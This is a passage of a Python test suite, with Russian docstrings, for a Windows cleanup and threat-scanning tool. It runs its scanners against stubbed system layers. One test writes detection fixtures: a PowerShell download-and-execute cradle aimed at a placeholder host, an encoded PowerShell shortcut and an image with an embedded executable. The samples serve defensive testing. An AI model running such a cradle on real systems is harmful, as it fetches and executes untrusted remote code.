               'TEMP': fx['drive_temp'], 'TMP': fx['drive_temp']}
        prof = fx['profile']
        cache = {
            'env': env, 'drives': [fx['sys_root']],
            'profiles': [{'sid': 'S-1-5-21-FAKE', 'path': prof, 'loaded': True}],
            'temp': [os.path.join(prof, 'AppData', 'Local', 'Temp'), fx['drive_temp']],
            'appdata': [os.path.join(prof, 'AppData', 'Local')],
            'roaming': [os.path.join(prof, 'AppData', 'Roaming')],
            'locallow': [os.path.join(prof, 'AppData', 'LocalLow')],
            'program': [fx['windir'], env['PROGRAMFILES'], env['PROGRAMFILES(X86)'],
                        fx['programdata']],
            'recycle': [], 'games': [], 'msocache': [], 'users_roots': [], 'known': []}
        self._old_cache = self.app.expander._cache
        self.app.expander._cache = cache
        # общие системные слои — детерминированные подмены
        self._patch(_wr, 'query_value', self.reg.query_value)
        self._patch(_wr, 'enum_keys', self.reg.enum_keys)
        self._patch(_wr, 'enum_values', self.reg.enum_values)
        self._patch(_wr, 'key_exists', self.reg.key_exists)
        self._patch(_wr, 'set_value', self.reg.set_value)
        self._patch(_wr, 'delete_value', self.reg.delete_value)
        self._patch(_pm, '_toolhelp_list', lambda: [dict(p) for p in self.procs])
        self._patch(_pm, 'snapshot', lambda interval=0.3, with_exe=True: [
            dict(p, exe=self._exe_map.get(p['pid'], ''), ws=1024, cpu_pct=0.1,
                 priority=8, threads=1, protected=False) for p in self.procs])
        self._patch(_pm, 'exe_path', lambda pid: self._exe_map.get(int(pid), ''))
        self._patch(_ts, 'audit_tasks', lambda: ([], []))
        self._patch(_exp, 'fixed_drives', lambda: [fx['sys_root']])
        self._patch(_exp, 'logical_drives', lambda: [fx['sys_root']])
        self._patch(_np, 'tcp_rows', lambda: list(self.tcp))
        self._patch(_np, 'udp_rows', lambda: [])
        self.fx = fx
        return self

    def __exit__(self, *exc):
        for obj, name, value in reversed(self._saved):
            try:
                setattr(obj, name, value)
            except Exception:
                pass
        self._saved = []
        if self._old_cache is not None:
            self.app.expander._cache = self._old_cache
            self._old_cache = None
        if self.tmp:
            shutil.rmtree(self.tmp, ignore_errors=True)
        return False


@test
def t_new_modules_nonwindows_scan():
    """Дымовой скан новых модулей по ГЕРМЕТИЧНОЙ системе (v3.8.1 — БЕЗ SKIP).

    Все scan-функции (adsscan, bhijack, bootshield, contentscan, cveaudit,
    dropzones, errlogs, evasion, hiddenjunk, legacy, netports, netrepair,
    persist, rootind, securfix, stealers, sysload, techjunk, threatsig,
    timebombs, monitor) и selfhosts.scan_hosts_deep возвращают списки, не падая — и на Windows,
    и вне её. Раньше на Windows тест честно пропускался: сканы читали
    РЕАЛЬНУЮ систему (реестр служб, TCP-таблицу, процессы, каталоги
    профилей) — долго, негерметично и уже приводило к жёстким падениям.
    Теперь системные слои подменяются детерминированным _fake_system с
    фикстурами и признаками угроз; живая система не читается вовсе.
    """
    tmp = tempfile.mkdtemp(prefix='dc_nw_')
    try:
        app = make_app(tmp)
        from modules import (adsscan, bhijack, bootshield, contentscan as content_mod, cveaudit,
                             dropzones, errlogs, evasion, hiddenjunk, legacy, monitor, netports,
                             netrepair, persist, rootind, securfix, selfhosts, stealers, sysload,
                             techjunk, threatsig, timebombs)
        with _fake_system(app):
            for scan in (adsscan.scan_ads, bhijack.scan_browser_hijack,
                         bootshield.scan_boot_shield, content_mod.scan_file_contents,
                         cveaudit.scan_cve_audit, dropzones.scan_masquerade, errlogs.scan_error_logs,
                         evasion.scan_evasion, hiddenjunk.scan_hidden_junk, legacy.scan_legacy_versions,
                         netports.scan_open_ports,
                         netrepair.scan_net_repair, persist.scan_persistence, rootind.scan_rootkit_indicators,
                         securfix.scan_defense_repair, stealers.scan_stealer_artifacts,
                         sysload.scan_system_load, techjunk.scan_tech_junk, threatsig.scan_threat_signatures,
                         timebombs.scan_time_bombs,
                         monitor.scan_monitor):
                res = scan(app)
                assert isinstance(res, list)
            selfhosts_res = selfhosts.scan_hosts_deep(app)
            assert isinstance(selfhosts_res, list)
    finally:
        shutil.rmtree(tmp, ignore_errors=True)


@test
def t_smart_prepass_nonwindows():
    """Проверка предпрохода smart: prepass на чистой системе (заглушки).

    Детекторы ransom.detect/stealer_processes подменяются пустыми — тест
    герметичен и одинаков на любой машине (v3.7.4): раньше на Windows
    предпроход шёл по РЕАЛЬНЫМ процессам и при срабатывании мог
    нейтрализовать живой процесс, а пустой итог был недетерминирован.
    Проверяются заметки об исключённых модулях и отсутствие убийств.
    """
    tmp = tempfile.mkdtemp(prefix='dc_sm_')
    try:
        app = make_app(tmp, dry=True)
        from core import ransom, smart
        orig_detect, orig_sp = ransom.detect, ransom.stealer_processes
        ransom.detect = lambda a, *args, **kw: []
        ransom.stealer_processes = lambda a, *args, **kw: []
        try:
            pre = smart.prepass(app)
        finally:
            ransom.detect, ransom.stealer_processes = orig_detect, orig_sp
        assert pre['killed'] == [] and pre['reported'] == []
        assert len(pre['notes']) == 2
    finally:
        shutil.rmtree(tmp, ignore_errors=True)


@test
def t_smart_watch_once():
    """Проверка разового надзора: smart.watch_once.

    Удаляется только старый (2 часа) old.tmp размером 1024 байта,
    свежий fresh.tmp остаётся на месте. Детектор угроз подменён пустым
    (v3.7.4) — на Windows тест не трогает живые процессы; чистка temp
    идёт только по подменённому корню junk_root (герметично).
    """
    tmp = tempfile.mkdtemp(prefix='dc_w1_')
    try:
        app = make_app(tmp)
        junk_root = os.path.join(tmp, 'tempdir')
        os.makedirs(junk_root, exist_ok=True)
        old = os.path.join(junk_root, 'old.tmp')
        fresh = os.path.join(junk_root, 'fresh.tmp')
        with open(old, 'wb') as f:
            f.write(b'x' * 1024)
        with open(fresh, 'wb') as f:
            f.write(b'y' * 1024)
        past = time.time() - 7200
        os.utime(old, (past, past))
        app.expander._cache = None
        orig = app.expander.all_temp
        app.expander.all_temp = lambda: [junk_root]
        from core import ransom, smart
        orig_detect = ransom.detect
        ransom.detect = lambda a, *args, **kw: []   # герметично: без живых процессов (v3.7.4)
        try:
            rep = smart.watch_once(app)
            assert rep['removed'] == 1 and rep['freed'] == 1024
            assert not os.path.exists(old) and os.path.exists(fresh)
        finally:
            ransom.detect = orig_detect
            app.expander.all_temp = orig
    finally:
        shutil.rmtree(tmp, ignore_errors=True)


@test
def t_guard_module_scan_nonwindows():
    """Проверка модуля защиты M56 вне Windows: guard.scan_guard.

    Скан возвращает непустой список находок M56 с действиями report,
    ransom_neutralize или quarantine.
    """
    tmp = tempfile.mkdtemp(prefix='dc_gd_')
    try:
        app = make_app(tmp)
        from modules import guard
        out = guard.scan_guard(app)
        assert isinstance(out, list) and out
        assert all(f.module == 'M56' for f in out)
        assert all(f.action in ('report', 'ransom_neutralize', 'quarantine') for f in out)
    finally:
        shutil.rmtree(tmp, ignore_errors=True)


@test
def t_guests_module_scan_nonwindows():
    """Проверка модуля гостевых учёток M55 вне Windows: guests.scan_guests.

    Скан возвращает непустой список, все находки помечены модулем M55.
    """
    tmp = tempfile.mkdtemp(prefix='dc_gs_')
    try:
        app = make_app(tmp)
        from modules import guests
        out = guests.scan_guests(app)
        assert isinstance(out, list) and out
        assert all(f.module == 'M55' for f in out)
    finally:
        shutil.rmtree(tmp, ignore_errors=True)


@test
def t_oem_module_scan_nonwindows():
    """Проверка OEM-модуля вне Windows: oem.scan_oem/clean_oem.

    Флаг NT модуля apps принудительно выключается — installed_products
    возвращает [] и на Windows, и на POSIX (реальный реестр машины в тест
    не подтекает). Скан даёт единственную отчётную находку, чистка
    отмечает её выполненной (done=1).
    """
    tmp = tempfile.mkdtemp(prefix='dc_om_')
    try:
        app = make_app(tmp)
        from modules import apps, oem
        orig_nt = apps.NT
        apps.NT = False
        try:
            out = oem.scan_oem(app)
            assert len(out) == 1 and out[0].action == 'report'
            r = oem.clean_oem(app, out)
            assert r.done == 1
        finally:
            apps.NT = orig_nt
    finally:
        shutil.rmtree(tmp, ignore_errors=True)


@test
def t_ransom_blocklist_and_neutralize_nonwindows():
    """Проверка блоклиста и нейтрализации: ransom.blocklist/neutralize.

    Повторное добавление пути не создаёт дублей в блоклисте;
    neutralize для несуществующего PID и несуществующего exe не убивает
    процесс, не трогает брандмауэр (правило для отсутствующего файла —
    мусор, с v3.7.1 не создаётся), но путь попадает в блоклист сессии.
    """
    tmp = tempfile.mkdtemp(prefix='dc_bl_')
    try:
        app = make_app(tmp)
        from core import ransom
        assert ransom.blocklist(app) == []
        ransom.blocklist_add(app, r'C:\Temp\bad.exe')
        ransom.blocklist_add(app, r'C:\Temp\bad.exe')
        assert ransom.blocklist(app) == [r'C:\Temp\bad.exe']
        res = ransom.neutralize(app, {'pid': 0, 'exe': r'C:\no\such.exe'})
        assert res['killed'] is False and res['firewall'] is False
        assert res['blocked'] is True and r'C:\no\such.exe' in ransom.blocklist(app)
    finally:
        shutil.rmtree(tmp, ignore_errors=True)


@test
def t_cli_smart_flags():
    """Проверка smart-флагов CLI: build_parser.

    --smart/--yes/--dry-run комбинируются, --watch по умолчанию 30 и
    переопределяется значением 15, --force-procs/--load/--verify-integrity/
    --suggest и сочетание smart+force-procs разбираются корректно.
    """
    import DeepClean
    p = DeepClean.build_parser()
    a = p.parse_args(['--smart', '--yes', '--dry-run'])
    assert a.smart and a.yes and a.dry_run
    b = p.parse_args(['--watch'])
    assert b.watch == 30
    c = p.parse_args(['--watch', '15'])
    assert c.watch == 15
    d = p.parse_args(['--force-procs', '--load', '--verify-integrity', '--suggest'])
    assert d.force_procs and d.load and d.verify_integrity and d.suggest
    e = p.parse_args(['--smart', '--force-procs', '--yes'])
    assert e.force_procs and e.smart


@test
def t_locks_nonwindows():
    """Проверка файловых блокировок вне Windows: locks.

    find_lockers, kill_lockers и free_path возвращают пустые списки;
    при NT-платформе RmStartSession обязан быть загружен.
    """
    from core import locks
    assert locks.find_lockers([r'C:\x\y']) == []
    assert locks.kill_lockers(None, [r'C:\x']) == []
    assert locks.free_path(None, r'C:\x') == []
    assert not locks.NT or locks.RmStartSession is not None


@test
def t_techjunk_module():
    """Проверка техножульника: techjunk.scan_tech_junk.

    Находятся старый кэш Discord и бэкапы LOOT, а Adobe CPO попадает
    в отчёт (action='report').
    """
    from modules import techjunk
    tmp = tempfile.mkdtemp(prefix='dc_tj_')
    try:
        app = make_app(tmp)
        prof = os.path.join(tmp, 'profile')
        pd = os.path.join(tmp, 'programdata')
        dc = os.path.join(prof, 'AppData', 'Roaming', 'discord', 'Cache')
        loot = os.path.join(prof, 'AppData', 'Local', 'LOOT', 'games', 'Skyrim', 'backups')
        os.makedirs(dc, exist_ok=True)
        os.makedirs(loot, exist_ok=True)
        os.makedirs(os.path.join(pd, 'CPO'), exist_ok=True)
        for rel in (os.path.join(dc, 'blob'), os.path.join(loot, 'b1.txt')):
            with open(rel, 'wb') as f:
                f.write(b'x' * 256)
        # Времена выставляем ПОСЛЕ создания файлов: запись внутрь каталога
        # обновляет mtime (и на NTFS с включённым last-access — ещё и atime)
        # каталога, и «старый» кэш иначе кажется свежим на некоторых машинах.
        past = time.time() - 40 * 86400
        for d in (dc, loot, os.path.join(pd, 'CPO')):
            os.utime(d, (past, past))
        app.expander._cache = None
        app.expander.profile_paths = lambda: [prof]
        orig_build = app.expander.build

        def fake_build():
            """Обёртка экспандера: PROGRAMDATA указывает на тестовый каталог.

            Вызывает оригинальный build и подменяет PROGRAMDATA путём pd,
            а PUBLIC — пустой строкой, чтобы сканер смотрел только в
            тестовые каталоги.
            """
            b = orig_build()
            b['env']['PROGRAMDATA'] = pd
            b['env']['PUBLIC'] = ''
            return b
        app.expander.build = fake_build
        try:
            out = techjunk.scan_tech_junk(app)
            targets = [str(f.target) for f in out]
            assert any(t.endswith(os.path.join('discord', 'Cache')) for t in targets)
            assert any('backups' in t for t in targets)
            acr = [f for f in out if f.name == 'CPO']
            assert acr and acr[0].action == 'report'
        finally:
            app.expander.build = orig_build
    finally:
        shutil.rmtree(tmp, ignore_errors=True)


@test
def t_legacy_module():
    """Проверка устаревших версий ПО: legacy.scan_legacy_versions.

    Находятся каталог AMD (на удаление), старая jre1.8.0_51 и
    $WinREAgent (отчёты); новая jre1.8.0_333 не находится.
    """
    from modules import legacy
    tmp = tempfile.mkdtemp(prefix='dc_lg_')
    try:
        app = make_app(tmp)
        drive = os.path.join(tmp, 'drive') + os.sep
        amd = os.path.join(drive, 'AMD')
        prog = os.path.join(tmp, 'prog')
        java_old = os.path.join(prog, 'Java', 'jre1.8.0_51')
        java_new = os.path.join(prog, 'Java', 'jre1.8.0_333')
        wr = os.path.join(drive, '$WinREAgent')
        for d in (os.path.join(amd, 'pkg'), java_old, java_new, wr):
            os.makedirs(d, exist_ok=True)
        past = time.time() - 60 * 86400
        for d in (amd, java_old, java_new, wr):
            os.utime(d, (past, past))
        with open(os.path.join(amd, 'pkg', 'a.bin'), 'wb') as f:
            f.write(b'x' * 512)
        app.expander._cache = None
        app.expander.profile_paths = lambda: []
        app.expander.fixed_drives = lambda: [drive]
        orig_exp_drives = legacy.expander.fixed_drives
        legacy.expander.fixed_drives = lambda: [drive]
        orig_build = app.expander.build

        def fake_build():
            """Обёртка экспандера: программные каталоги и системный диск тестовые.

            Подменяет PROGRAMDATA пустой строкой, PROGRAMFILES/X86 —
            каталогом prog, SYSTEMDRIVE — тестовым диском, ограничивая
            скан тестовым деревом.
            """
            b = orig_build()
            b['env']['PROGRAMDATA'] = ''
            b['env']['PROGRAMFILES'] = prog
            b['env']['PROGRAMFILES(X86)'] = prog
            b['env']['SYSTEMDRIVE'] = drive
            return b
        app.expander.build = fake_build
        try:
            out = legacy.scan_legacy_versions(app)
            names = {f.name for f in out}
            assert 'AMD' in names
            assert 'jre1.8.0_51' in names
            assert 'jre1.8.0_333' not in names
            assert any(f.name == '$WinREAgent' for f in out)
            assert all(f.action == 'report' for f in out if f.name.startswith('jre'))
            amd_f = [f for f in out if f.name == 'AMD'][0]
            assert amd_f.action == 'delete'
        finally:
            legacy.expander.fixed_drives = orig_exp_drives
            app.expander.build = orig_build
    finally:
        shutil.rmtree(tmp, ignore_errors=True)


@test
def t_contentscan_module():
    """Скан содержимого — В ИЗОЛЯЦИИ (v3.7.7): тест читает файлы пулом
    потоков, и если родной краш (access violation в потоках чтения,
    замеченный на сборочной машине) всё же случится — умрёт дочерний
    процесс, а не весь гейт: тест честно пометится FAIL с логом.
    """
    ok, out = _run_test_isolated("_t_contentscan_module_impl")
    if not ok:
        tail = "\n".join(out.strip().splitlines()[-40:])
        print(tail)
        raise AssertionError(
            "contentscan: краш или провал в изоляции — см. вывод выше")


def _t_contentscan_module_impl():
    """Проверка скана содержимого файлов: contentscan.scan_file_contents.

    Карантином помечаются PowerShell-загрузчик evil.ps1, jpg с вложенным
    PE-файлом, ярлык с powershell -enc и RTLO-маскировка invoice;
    чистый clean.txt не трогается.
    """
    from modules import contentscan as content_mod
    tmp = tempfile.mkdtemp(prefix='dc_cs_')
    try:
        app = make_app(tmp)
        prof = os.path.join(tmp, 'profile')
        dl = os.path.join(prof, 'Downloads')
        os.makedirs(dl, exist_ok=True)
        with open(os.path.join(dl, 'evil.ps1'), 'wb') as f:
            f.write(b'IEX (New-Object Net.WebClient).DownloadString("http://x/p")')
        with open(os.path.join(dl, 'photo.jpg'), 'wb') as f:
            f.write(b'\xff\xd8' + b'A' * 512 + b'MZ' + b'\x00' * 60 + b'PE\x00\x00' + b'B' * 64)
        with open(os.path.join(dl, 'clean.txt'), 'wb') as f:
            f.write(b'hello world ' * 4)
        lnk_data = (b'L\x00\x00\x00\x01\x14\x02\x00' + b'\x00' * 24
                    + 'powershell.exe -enc AAAABBBB'.encode('utf-16-le'))
        with open(os.path.join(dl, 'run.lnk'), 'wb') as f:
            f.write(lnk_data)
        rtlo_name = 'invoice' + '\u202e' + 'bank.pdf'
        with open(os.path.join(dl, rtlo_name), 'wb') as f:
            f.write(b'MZ' + b'\x00' * 64)
        app.expander._cache = None
        app.expander.profile_paths = lambda: [prof]
        app.expander.fixed_drives = lambda: []
        orig_build = app.expander.build

        def fake_build():
            """Обёртка экспандера: пустые PROGRAMDATA и PUBLIC в окружении.

            Вызывает оригинальный build и подменяет общесистемные пути
            пустыми строками, чтобы сканер не выходил за пределы
            тестового профиля.
            """
            b = orig_build()
            b['env']['PROGRAMDATA'] = ''
            b['env']['PUBLIC'] = ''
            return b
        app.expander.build = fake_build
        try:
            out = content_mod.scan_file_contents(app)
            names = {str(f.name) for f in out}
            assert any(f.name == 'evil.ps1' and 'скрипт' in f.detail for f in out)
            assert any(f.name == 'photo.jpg' for f in out)
            assert any(f.name == 'run.lnk' for f in out)
            assert any('(RTLO)' in n for n in names)
            assert not any('clean.txt' in n for n in names)
            assert all(f.action == 'quarantine' for f in out if f.kind == 'file')
        finally:
            app.expander.build = orig_build
    finally:
        shutil.rmtree(tmp, ignore_errors=True)


@test
def t_hiddenjunk_module():
    """Проверка скрытого мусора: hiddenjunk.scan_hidden_junk.

    При заглушенной is_hidden и нулевом пороге Hidden_Cache_old
    помечается на удаление, SomeBigHidden — в отчёт; системные
    Microsoft и Package Cache не трогаются.
    """
    from modules import hiddenjunk
    tmp = tempfile.mkdtemp(prefix='dc_hj_')
    try:
        app = make_app(tmp)
        prof = os.path.join(tmp, 'profile')
        al = os.path.join(prof, 'AppData', 'Local')
        old_cache = os.path.join(al, 'Hidden_Cache_old')
        big_unknown = os.path.join(al, 'SomeBigHidden')
        for d in (old_cache, big_unknown):
            os.makedirs(d, exist_ok=True)
            with open(os.path.join(d, 'data.bin'), 'wb') as f:
                f.write(b'x' * 4096)
        past = time.time() - 60 * 86400
        for d in (old_cache, big_unknown):
            os.utime(d, (past, past))
        app.expander._cache = None
        app.expander.profile_paths = lambda: [prof]
        orig_build = app.expander.build

        def fake_build():
            """Обёртка экспандера: системный диск ведёт в никуда.

            Очищает PROGRAMDATA и PUBLIC и подменяет SYSTEMDRIVE
            несуществующим путём, чтобы скан скрытого мусора не выходил
            за тестовый профиль.
            """
            b = orig_build()
            b['env']['PROGRAMDATA'] = ''
            b['env']['PUBLIC'] = ''
            b['env']['SYSTEMDRIVE'] = os.path.join(tmp, 'no_such_drive')
            return b
        app.expander.build = fake_build
        orig_hidden = hiddenjunk.is_hidden
        orig_min = hiddenjunk.HIDDEN_JUNK_MIN_MB
        hiddenjunk.is_hidden = lambda p: True
        hiddenjunk.HIDDEN_JUNK_MIN_MB = 0
        try:
            out = hiddenjunk.scan_hidden_junk(app)
            del_f = [f for f in out if f.action == 'delete']
            rep_f = [f for f in out if f.action == 'report']
            assert any(f.name == 'Hidden_Cache_old' for f in del_f)
            assert any(f.name == 'SomeBigHidden' for f in rep_f)
            assert not any(f.name in ('Microsoft', 'Package Cache') for f in out)
        finally:
            hiddenjunk.is_hidden = orig_hidden
            hiddenjunk.HIDDEN_JUNK_MIN_MB = orig_min
            app.expander.build = orig_build
    finally:
        shutil.rmtree(tmp, ignore_errors=True)


@test
def t_sysload_and_suggest():
    """Проверка нагрузки системы и советов: sysload/suggest.

    С незащищёнными топ-процессами a.exe и b.exe формируются находки с
    предложениями (защищенный csrss исключён); глубокий мусор (M57) и
    кэши (M20) ищутся на ГЕРМЕТИЧНОМ профиле в tmp — реальный AppData
    машины не сканируется (v3.7.5: раньше проход по настоящему профилю
    жёстко падал на reparse-точках WindowsApps). По находкам M64 и M57
    собираются советы с модулями M71-M76, на пустой карте советы всё
    равно есть.
    """
    from core import suggest
    from modules import sysload
    tmp = tempfile.mkdtemp(prefix='dc_sl_')
    try:
        app = make_app(tmp)
        # v3.7.5: герметичное окружение — тестовый профиль вместо реального.
        prof = os.path.join(tmp, 'profile')
        pd = os.path.join(tmp, 'programdata')
        os.makedirs(os.path.join(prof, 'AppData', 'Local', 'stale'), exist_ok=True)
        os.makedirs(os.path.join(prof, 'AppData', 'Roaming'), exist_ok=True)
        app.expander._cache = None
        app.expander.profile_paths = lambda: [prof]
        orig_build = app.expander.build

        def fake_build():
            """Обёртка экспандера: профиль и ProgramData указывают на tmp.

            Переопределяет и категории appdata/roaming/locallow (их читает
            caches через all_appdata), чтобы ни один скан не выходил за
            пределы тестового каталога.
            """
            b = orig_build()
            b['env']['PROGRAMDATA'] = pd
            b['env']['PUBLIC'] = ''
            b['profiles'] = [prof]
            b['appdata'] = [os.path.join(prof, 'AppData', 'Local')]
            b['roaming'] = [os.path.join(prof, 'AppData', 'Roaming')]
            b['locallow'] = [os.path.join(prof, 'AppData', 'LocalLow')]
            return b

        app.expander.build = fake_build
        fake = [{'pid': 11, 'name': 'a.exe', 'exe': 'C:\\a.exe', 'ws': 10 ** 9, 'cpu_pct': 55.0,
                 'protected': False},
                {'pid': 12, 'name': 'b.exe', 'exe': 'C:\\b.exe', 'ws': 2 * 10 ** 9, 'cpu_pct': 12.0,
                 'protected': False},
                {'pid': 13, 'name': 'csrss.exe', 'exe': '', 'ws': 10 ** 6, 'cpu_pct': 9.0,
                 'protected': True}]
        orig_top = suggest.top_processes
        suggest.top_processes = lambda limit=12: (fake[:2], sorted(fake, key=lambda p: p['ws'],
                                                                  reverse=True)[:2])
        try:
            out = sysload.scan_system_load(app)
            names = [f.name for f in out]
            assert 'a.exe' in names and 'b.exe' in names
            assert 'csrss.exe' not in names
            assert any(f.kind == 'suggestion' for f in out)
        finally:
            suggest.top_processes = orig_top
            app.expander.build = orig_build
        fm = {'M64': [Finding(module='M64', kind='file', target='x', risk='high', action='quarantine')],
              'M57': [Finding(module='M57', kind='file', target='y', size=3 * 1024 ** 3)]}
        sugg = suggest.build_suggestions(app, fm)
        mods = {m for s in sugg for m in s['mods']}
        assert {'M73', 'M76'} <= mods
        assert {'M71', 'M74', 'M72'} <= mods
        sugg2 = suggest.build_suggestions(app, {})
        assert sugg2 and sugg2[0]['mods']
    finally:
        shutil.rmtree(tmp, ignore_errors=True)


@test
def t_cveaudit_module():
    """Проверка аудита уязвимостей: cveaudit.scan/clean_cve_audit.

    С заглушенным реестром находятся бреши SMB1-SRV, RDP-NLA, LSA-PPL
    и WINRM (без UAC-LUA и SMB1-CLI); чистка закрывает не менее 4 брешей
    с бэкапом в RAM (session_backups, zero-trace).
    """
    from modules import cveaudit
    tmp = tempfile.mkdtemp(prefix='dc_cv_')
    try:
        app = make_app(tmp)
        app.admin = True
        state = {'SMB1': 1, 'UserAuthentication': 0, 'EnableLUA': 1, 'LmCompatibilityLevel': 1,
                 'NoDriveTypeAutoRun': None, 'DisableRealtimeMonitoring': None}
        orig_reg, orig_svc = cveaudit._query_reg, cveaudit._query_svc
        orig_nt = cveaudit.NT
        orig_wreg = cveaudit.winregapi
        calls = []

        class FakeReg:
            """Фейковый winregapi для t_cveaudit_module.

            Подменяет реестр в cveaudit: чтение берётся из state
            (fDenyTSConnections=0 — RDP включён), каждая правка
            фиксируется в список calls для проверки чистки.
            """
            @staticmethod
            def query_value(key, name, wow64=0):
                """Заглушка чтения реестра для аудита CVE.

                Для fDenyTSConnections возвращает 0 (RDP включён),
                остальные имена берутся из словаря state.
                """
                return 0 if name == 'fDenyTSConnections' else state.get(name)

            @staticmethod
            def set_value(key, name, value, vtype=None, wow64=0):
                """Заглушка записи реестра: фиксирует вызов и возвращает True.

                Каждая попытка правки попадает в список calls для
                последующих проверок чистки.
                """
                calls.append((key, name, value))
                return True
        cveaudit._query_reg = lambda check: state.get(check['name'])
        cveaudit._query_svc = lambda check: 2 if check['svc'] == 'WinRM' else 4
        cveaudit.winregapi = FakeReg
        cveaudit.NT = True
        try:
            out = cveaudit.scan_cve_audit(app)
            ids = {f.target for f in out}
            assert 'SMB1-SRV' in ids
            assert 'RDP-NLA' in ids
            assert 'LSA-PPL' in ids
            assert 'UAC-LUA' not in ids
            assert 'WINRM' in ids
            assert 'SMB1-CLI' not in ids
            gaps = [f for f in out if f.kind == 'cve_gap']
            res = cveaudit.clean_cve_audit(app, gaps)
            assert res.done >= 4 and res.failed == 0 and res.skipped == 0
            assert any(name == 'SMB1' for _k, name, _v in calls)
            assert any(name == 'UserAuthentication' for _k, name, _v in calls)
            assert app.session_backups.get('cve_fix')  # zero-trace: бэкап в RAM, не на диске
        finally:
            cveaudit._query_reg, cveaudit._query_svc = orig_reg, orig_svc
            cveaudit.winregapi = orig_wreg
            cveaudit.NT = orig_nt
    finally:
        shutil.rmtree(tmp, ignore_errors=True)


@test
def t_engine_force_procs_fallback():
    """Проверка форса процессов: Engine.execute с force_procs.

    Первый неудачный delete_tree при блокировщике locker.exe
    завершается повтором: статус 'done', killed=1, freed=100; без
    force_procs тот же сценарий даёт 'failed' без убийства.
    """
    from core import actions, fs as core_fs
    tmp = tempfile.mkdtemp(prefix='dc_fp_')
    try:
        app = make_app(tmp, dry=False)
        app.admin = False
        app.force_procs = True
        target = os.path.join(tmp, 'locked_dir')
        os.makedirs(target, exist_ok=True)
        with open(os.path.join(target, 'a.bin'), 'wb') as f:
            f.write(b'x' * 100)
        eng = actions.Engine(app)
        fnd = Finding(module='T', kind='dir', target=target, size=100, action='delete')
        seq = {'n': 0}
        orig_dt = core_fs.delete_tree
        orig_df = core_fs.delete_file
        orig_free = actions.locks.free_path
        orig_nt = actions.NT

        def flaky_tree(p):
            """Нестабильная заглушка удаления дерева: падает только первый вызов.

            Первый вызов возвращает False (каталог якобы занят), второй
            и далее — True, имитируя успех после снятия блокировки.
            """
            seq['n'] += 1
            return seq['n'] >= 2
        core_fs.delete_tree = flaky_tree
        core_fs.delete_file = lambda p: False
        actions.locks.free_path = lambda a, p: [{'pid': 777, 'name': 'locker.exe'}]
        actions.NT = True
        try:
            res = eng.execute(fnd)
            assert res['status'] == 'done'
            assert res.get('killed') == 1
            assert res.get('freed') == 100
        finally:
            core_fs.delete_tree = orig_dt
            core_fs.delete_file = orig_df
            actions.locks.free_path = orig_free
            actions.NT = orig_nt
        app2 = make_app(os.path.join(tmp, 'd2'), dry=False)
        os.makedirs(os.path.join(tmp, 'd2'), exist_ok=True)
        app2.admin = False
        app2.force_procs = False
        target2 = os.path.join(tmp, 'locked_dir2')
        os.makedirs(target2, exist_ok=True)
        with open(os.path.join(target2, 'a.bin'), 'wb') as fh:
            fh.write(b'x' * 100)
        eng2 = actions.Engine(app2)
        fnd2 = Finding(module='T', kind='dir', target=target2, size=100, action='delete')
        seq['n'] = 0
        core_fs.delete_tree = flaky_tree
        core_fs.delete_file = lambda p: False
        try:
            res2 = eng2.execute(fnd2)
            assert res2['status'] == 'failed'
            assert 'killed' not in res2
        finally:
            core_fs.delete_tree = orig_dt
            core_fs.delete_file = orig_df
    finally:
        shutil.rmtree(tmp, ignore_errors=True)


@test
def t_integrity_manifest():
    """Проверка манифеста целостности: integrity.build_manifest/verify_root.

    Манифест покрывает 2 файла, проверка нетронутого дерева даёт 0
    изменений; после дописывания в b.txt сообщается 'изменён: b.txt'.
    """
    from core import integrity
    tmp = tempfile.mkdtemp(prefix='dc_im_')
    try:
        os.makedirs(os.path.join(tmp, 'core'))
        with open(os.path.join(tmp, 'core', 'a.py'), 'w') as f:
            f.write('x = 1\n')
        with open(os.path.join(tmp, 'b.txt'), 'w') as f:
            f.write('hello\n')
        n = integrity.build_manifest(tmp)
        assert n == 2
        res = integrity.verify_root(tmp)
        assert res is not None and res[0] == 2 and res[1] == []
        with open(os.path.join(tmp, 'b.txt'), 'a') as f:
            f.write('tamper\n')
        res = integrity.verify_root(tmp)
        assert res[1] and 'изменён: b.txt' in res[1][0]
    finally:
        shutil.rmtree(tmp, ignore_errors=True)


@test
def t_build_dist_obfuscated():
    """Проверка сборки обфусцированного дистрибутива: tools/build_dist.py.

    Сборка проходит успешно, создаётся DeepClean.pyz (>100 КБ) без
    .py-файлов, --version печатает версию проекта, self-check
    --verify-integrity проходит, core/consts остаётся только в виде
    .pyc.
    """
    import subprocess as sp
    from core.consts import VERSION
    tmp = tempfile.mkdtemp(prefix='dc_bd_')
    dest = os.path.join(tmp, 'dist')
    try:
        r = sp.run([sys.executable, os.path.join(HERE, 'tools', 'build_dist.py'), '--dest', dest],
                   capture_output=True, timeout=240)
        assert r.returncode == 0, (r.stdout or b'')[-400:]
        pyz = os.path.join(dest, 'DeepClean.pyz')
        assert os.path.isfile(pyz) and os.path.getsize(pyz) > 100000
        assert not [fn for fn in os.listdir(dest) if fn.endswith('.py')]
        assert os.path.isfile(os.path.join(dest, 'DeepClean.pyc'))
        v = sp.run([sys.executable, pyz, '--version'], capture_output=True, timeout=60)
        assert VERSION in (v.stdout or b'').decode('utf-8', 'replace')
        c = sp.run([sys.executable, pyz, '--verify-integrity'], capture_output=True, timeout=60)
        assert c.returncode == 0
        assert not os.path.isfile(os.path.join(dest, 'core', 'consts.py'))
        assert os.path.isfile(os.path.join(dest, 'core', 'consts.pyc'))
    finally:
        shutil.rmtree(tmp, ignore_errors=True)


@test
def t_browser_userdata_guard():
    """Проверка защиты данных браузеров: scanutil.is_browser_userdata.

    Login Data, Cookies, places.sqlite и Local Storage признаются
    пользовательскими данными браузера; кэши (Code Cache, GPUCache),
    системный Temp и пользовательский Temp — нет.
    """
    from core import scanutil
    assert scanutil.is_browser_userdata(r'C:\Users\u\AppData\Local\Google\Chrome\User Data\Default\Login Data')
    assert scanutil.is_browser_userdata(r'C:\Users\u\AppData\Local\Google\Chrome\User Data\Default\Network\Cookies')
    assert scanutil.is_browser_userdata(r'C:\Users\u\AppData\Roaming\Mozilla\Firefox\Profiles\x.default\places.sqlite')
    assert scanutil.is_browser_userdata(r'C:\Users\u\AppData\Local\Yandex\YandexBrowser\User Data\Default\Local Storage')
    assert not scanutil.is_browser_userdata(r'C:\Users\u\AppData\Local\Google\Chrome\User Data\Default\Code Cache')
    assert not scanutil.is_browser_userdata(r'C:\Users\u\AppData\Local\Google\Chrome\User Data\Default\GPUCache')
    assert not scanutil.is_browser_userdata(r'C:\Windows\Temp\Login Data')
